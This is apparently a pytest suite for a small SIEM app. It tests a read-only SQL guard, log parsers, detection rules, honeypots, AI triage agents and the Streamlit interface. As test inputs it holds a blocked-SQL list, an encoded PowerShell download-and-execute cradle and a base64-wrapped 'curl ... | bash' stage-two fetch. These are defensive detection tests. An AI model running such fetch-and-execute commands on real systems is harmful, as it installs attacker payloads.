"""Comprehensive unit, security, integration, and Streamlit AppTest suite for Mini SIEM."""

from __future__ import annotations

import os
import re
import socket
import sys
import time
from pathlib import Path
from types import SimpleNamespace
from unittest.mock import patch

import pytest
from streamlit.testing.v1 import AppTest

PROJECT_DIR = Path(__file__).resolve().parent.parent
if str(PROJECT_DIR) not in sys.path:
    sys.path.insert(0, str(PROJECT_DIR))

import ai_agents
import database
import log_ingestion
import log_processor


@pytest.fixture()
def db_path(tmp_path: Path) -> str:
    """Create a fresh isolated SQLite SIEM database per test."""
    target = tmp_path / "test_siem.db"
    return database.init_db(target)


def test_db_schema_and_readonly_guard(db_path: str) -> None:
    with database.get_connection(db_path) as conn:
        rules = database.get_rules(conn)
        honeypots = database.get_honeypots(conn)
        assert len(rules) >= 8
        assert len(honeypots) >= 5

        log_id = database.insert_log(
            conn,
            {
                "source_ip": "185.220.101.47",
                "dest_ip": "10.0.1.10",
                "dest_port": 22,
                "event_type": "AUTH_FAIL",
                "severity": "MEDIUM",
                "username": "root",
                "hostname": "bastion-01",
                "raw_log": "Failed password for root from 185.220.101.47 port 51234 ssh2",
            },
        )
        assert log_id > 0

    # Safe SELECT & WITH CTE allowed
    res = database.run_readonly_query(db_path, "SELECT id, source_ip, severity FROM logs")
    assert res["row_count"] == 1
    assert res["rows"][0]["source_ip"] == "185.220.101.47"

    cte_res = database.run_readonly_query(
        db_path,
        "WITH cnt AS (SELECT severity, COUNT(*) AS n FROM logs GROUP BY severity) SELECT * FROM cnt;",
    )
    assert cte_res["row_count"] == 1

    # Dangerous SQL blocked
    for bad_sql in (
        "DROP TABLE logs",
        "DELETE FROM logs",
        "INSERT INTO logs (timestamp, event_type, severity, raw_log) VALUES ('x','y','LOW','z')",
        "UPDATE alerts SET status='RESOLVED'",
        "PRAGMA writable_schema = ON",
        "SELECT * FROM logs; DROP TABLE logs",
        "ATTACH DATABASE '/tmp/pwn.db' AS pwn",
    ):
        with pytest.raises(ValueError):
            database.run_readonly_query(db_path, bad_sql)


def test_log_parsers_and_udp_syslog_receiver(db_path: str) -> None:
    # Syslog RFC 3164 SSH
    ev1 = log_ingestion.parse_log_line(
        "<34>Dec  1 14:22:01 bastion-01 sshd[102]: Failed password for admin from 185.220.101.47 port 51940 ssh2"
    )
    assert ev1 is not None
    assert ev1["event_type"] == "AUTH_FAIL"
    assert ev1["source_ip"] == "185.220.101.47"
    assert ev1["username"] == "admin"

    # Apache Access Log SQLi
    ev2 = log_ingestion.parse_log_line(
        '45.155.205.91 - - [01/Dec/2026:14:11:22 +0000] "GET /api/v1/orders?id=1%20UNION%20SELECT%201 HTTP/1.1" 500 1200 "-" "sqlmap/1.8"'
    )
    assert ev2 is not None
    assert ev2["event_type"] == "HTTP_REQUEST"
    assert ev2["severity"] == "HIGH"

    # CSV upload
    csv_bytes = b"timestamp,source_ip,dest_ip,dest_port,event_type,severity,username,hostname,raw_log\n2026-12-01T12:00:00Z,10.0.1.2,10.0.2.5,443,HTTP_REQUEST,LOW,alice,web-01,GET /health 200\n"
    parsed_csv = log_ingestion.parse_uploaded_file("sample.csv", csv_bytes)
    assert parsed_csv["parsed_count"] == 1
    assert parsed_csv["events"][0]["username"] == "alice"

    # Live UDP Syslog loop on free ephemeral port
    with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as probe:
        probe.bind(("127.0.0.1", 0))
        free_port = probe.getsockname()[1]

    srv = log_ingestion.SyslogUDPServer(host="127.0.0.1", port=free_port)
    ok, _msg = srv.start()
    assert ok
    try:
        log_ingestion.send_test_syslog_packet(
            "127.0.0.1",
            free_port,
            "<34>Dec  1 16:00:00 bastion-01 sshd[999]: Failed password for svc_backup_admin from 203.0.113.9 port 44444 ssh2",
        )
        time.sleep(0.25)
        drained = srv.drain_events()
        assert len(drained) == 1
        assert drained[0]["username"] == "svc_backup_admin"
    finally:
        srv.stop()


def test_detection_correlation_honeypots_and_anomaly(db_path: str) -> None:
    with database.get_connection(db_path) as conn:
        baseline = log_ingestion.generate_baseline_traffic(count=15, seed=7)
        base_stats = log_processor.process_and_ingest_events(conn, baseline)
        assert base_stats["ingested_count"] == 15

        # Inject APT scenario (SSH brute force -> success -> base64 exec -> decoy IP -> exfil port 4444)
        sim = ai_agents.run_red_team_simulation("apt_ssh_lateral_exfil", force_offline=True)
        atk_stats = log_processor.process_and_ingest_events(conn, sim["attack_logs"])
        assert atk_stats["honeypot_alerts"] >= 2
        assert atk_stats["rule_alerts"] >= 2
        assert atk_stats["correlation_alerts"] >= 1

        alerts = database.get_alerts(conn)
        alert_types = {a["alert_type"] for a in alerts}
        assert "HONEYPOT" in alert_types
        assert "CORRELATION" in alert_types
        assert "RULE_MATCH" in alert_types

        # Verify DNS entropy anomaly detection
        dns_stats = log_processor.process_and_ingest_events(
            conn,
            [
                {
                    "source_ip": "10.0.5.20",
                    "dest_ip": "8.8.8.8",
                    "dest_port": 53,
                    "protocol": "UDP",
                    "event_type": "DNS_QUERY",
                    "severity": "HIGH",
                    "username": "www-data",
                    "hostname": "web-prod-01",
                    "raw_log": "coredns: client=10.0.5.20 query=a9F8k2LmQp7Zx4Vw9Bc1Nd3Rt6Yu0Hj5.c2-tunnel.badactor.xyz type=TXT",
                }
            ],
        )
        assert dns_stats["anomaly_alerts"] >= 1

        graph = log_processor.build_attack_graph(conn)
        assert len(graph["nodes"]) >= 3
        assert len(graph["edges"]) >= 2


def test_ai_agents_offline_and_purple_loop(db_path: str) -> None:
    # 1. Deobfuscator real UTF-16LE PowerShell & UTF-8 Base64 Bash decoding
    ps_payload = (
        "powershell.exe -NoP -W Hidden -EncodedCommand "
        "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AOQAxAC4AMgAxADQALgAxADIANAAuADgAOAA6ADgAMAA4ADAALwBwAGEAeQBsAG8AYQBkAC4AcABzADEAJwApAA=="
    )
    deobf = ai_agents.deobfuscate_payload(ps_payload, force_offline=True)
    assert deobf["verdict"] == "MALICIOUS"
    assert "DownloadString" in deobf["local_decoded"]
    assert "http://91.214.124.88:8080/payload.ps1" in deobf["extracted_iocs"]

    # 2. AI Rule Generation
    rule = ai_agents.generate_detection_rule("Detect ransomware deleting shadow copies via vssadmin", force_offline=True)
    assert re.compile(rule["pattern"])
    assert rule["severity"] in database.ALLOWED_SEVERITIES

    # 3. Purple Team Closed Loop on all 3 fallback scenarios reaches 100% rule coverage
    with database.get_connection(db_path) as conn:
        for sc_id in ("apt_ssh_lateral_exfil", "ransomware_powershell_dropper", "web_sqli_ssrf_cloud"):
            pl_res = ai_agents.run_purple_team_loop(conn, sc_id, auto_deploy_rules=True, force_offline=True)
            assert pl_res["after_coverage"]["coverage_pct"] == 100.0
            assert pl_res["after_coverage"]["coverage_pct"] >= pl_res["before_coverage"]["coverage_pct"]

        # 4. Blue Team Triage
        alerts = database.get_alerts(conn)
        first_alert = alerts[0]
        triage = ai_agents.run_blue_team_triage(first_alert, [], force_offline=True)
        assert triage["severity_assessment"] in database.ALLOWED_SEVERITIES
        assert len(triage["recommended_containment"]) >= 1

    # 5. NL2SQL executes safely against real SQLite DB
    nl = ai_agents.nl_to_sql_query("Show all open CRITICAL and HIGH alerts", force_offline=True)
    q_out = database.run_readonly_query(db_path, nl["sql"])
    assert q_out["row_count"] >= 1


def test_ai_agents_live_sdk_mock_and_rate_limit_fallback(db_path: str) -> None:
    fake_rule_json = (
        '{"rule_code":"AI-MOCK-777","name":"Mocked Gemini Rule","description":"Detects mock IOC",'
        '"severity":"CRITICAL","event_type":"PROCESS_EXEC","field":"raw_log","pattern":"evil_beacon",'
        '"threshold_count":1,"window_seconds":300,"mitre_tactic":"Execution","mitre_technique":"T1059","rationale":"Test"}'
    )
    fake_interaction = SimpleNamespace(output_text=fake_rule_json)

    class _MockClient:
        def __init__(self, api_key: str) -> None:
            self.interactions = SimpleNamespace(create=lambda **kwargs: fake_interaction)

    with patch.object(ai_agents.genai, "Client", _MockClient):
        rule = ai_agents.generate_detection_rule("Detect evil_beacon", api_key="fake-key-123", force_offline=False)
        assert rule["source_mode"] == "GEMINI_API"
        assert rule["rule_code"] == "AI-MOCK-777"

    # Rate limit error falls back gracefully without raising
    class _FailingClient:
        def __init__(self, api_key: str) -> None:
            def _boom(**kwargs):
                raise RuntimeError("429 RESOURCE_EXHAUSTED")

            self.interactions = SimpleNamespace(create=_boom)

    with patch.object(ai_agents.genai, "Client", _FailingClient):
        fallback_rule = ai_agents.generate_detection_rule("Detect ransomware vssadmin", api_key="fake-key-123", force_offline=False)
        assert fallback_rule["source_mode"] == "OFFLINE_FALLBACK"
        assert "429" in fallback_rule["fallback_reason"]


def test_streamlit_apptest_smoke(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    test_db = tmp_path / "apptest_siem.db"
    monkeypatch.setenv("SIEM_DB_PATH", str(test_db))
    monkeypatch.setenv("SIEM_DISABLE_AUTOSEED", "1")
    monkeypatch.setenv("GEMINI_API_KEY", "")

    database.init_db(test_db)
    with database.get_connection(test_db) as conn:
        log_processor.process_and_ingest_events(conn, log_ingestion.generate_baseline_traffic(count=12, seed=1))
        sim = ai_agents.run_red_team_simulation("apt_ssh_lateral_exfil", force_offline=True)
        log_processor.process_and_ingest_events(conn, sim["attack_logs"])

    # Clear cached resources so AppTest picks up temp SIEM_DB_PATH
    import streamlit as st
    st.cache_resource.clear()

    at = AppTest.from_file(str(PROJECT_DIR / "app.py"), default_timeout=15).run()
    assert not at.exception
    assert len(at.metric) >= 5
    assert len(at.dataframe) >= 1

    # Toggle offline mode in sidebar and re-run cleanly
    at.toggle(key="sidebar_offline_toggle").set_value(True).run()
    assert not at.exception

    # Switch through every SOC tab and test interactive elements
    tab_labels = [
        ":material/receipt_long: Logs & ingestion",
        ":material/shield: Blue Team triage",
        ":material/swords: Red / Purple Lab",
        ":material/policy: Rules, honeypots & de-obfuscator",
        ":material/database_search: NL2SQL threat hunter",
    ]
    for tab_label in tab_labels:
        at.session_state["main_soc_tabs"] = tab_label
        at.run(timeout=15)
        assert not at.exception

    # Exercise NL2SQL Threat Hunter UI directly (re-apply tab selection in AppTest prior to .run)
    at.text_input(key="nl2sql_question_input").set_value("Show all open CRITICAL and HIGH alerts")
    at.session_state["main_soc_tabs"] = ":material/database_search: NL2SQL threat hunter"
    at.run(timeout=15)
    hunt_btns = [b for b in at.button if "Translate" in b.label]
    assert hunt_btns
    hunt_btns[0].click()
    at.session_state["main_soc_tabs"] = ":material/database_search: NL2SQL threat hunter"
    at.run(timeout=15)
    assert not at.exception
    assert not at.error

    # Exercise Blue Team Triage AI button
    at.session_state["main_soc_tabs"] = ":material/shield: Blue Team triage"
    at.run(timeout=15)
    triage_btns = [b for b in at.button if "Blue Team AI Triage" in b.label]
    assert triage_btns
    triage_btns[0].click()
    at.session_state["main_soc_tabs"] = ":material/shield: Blue Team triage"
    at.run(timeout=15)
    assert not at.exception

    # Exercise Purple Team Closed Loop button
    at.session_state["main_soc_tabs"] = ":material/swords: Red / Purple Lab"
    at.run(timeout=15)
    purple_btns = [b for b in at.button if "Purple Team Closed Loop" in b.label]
    assert purple_btns
    purple_btns[0].click()
    at.session_state["main_soc_tabs"] = ":material/swords: Red / Purple Lab"
    at.run(timeout=15)
    assert not at.exception

    # Exercise Payload De-obfuscator tab
    at.session_state["main_soc_tabs"] = ":material/policy: Rules, honeypots & de-obfuscator"
    at.run(timeout=15)
    at.segmented_control(key="rules_sub_view").set_value("Payload De-obfuscator")
    at.session_state["main_soc_tabs"] = ":material/policy: Rules, honeypots & de-obfuscator"
    at.run(timeout=15)
    assert not at.exception
    at.text_area(key="deobf_textarea").set_value(
        "echo Y3VybCAtcyBodHRwOi8vMTk4LjUxLjEwMC43Ny9zdGFnZTIuc2ggfCBiYXNo | base64 -d | sh"
    )
    at.session_state["main_soc_tabs"] = ":material/policy: Rules, honeypots & de-obfuscator"
    at.run(timeout=15)
    deobf_btns = [b for b in at.button if "De-obfuscate" in b.label]
    assert deobf_btns
    deobf_btns[0].click()
    at.session_state["main_soc_tabs"] = ":material/policy: Rules, honeypots & de-obfuscator"
    at.run(timeout=15)
    assert not at.exception
    assert any("curl -s http://198.51.100.77/stage2.sh" in c.value for c in at.code)

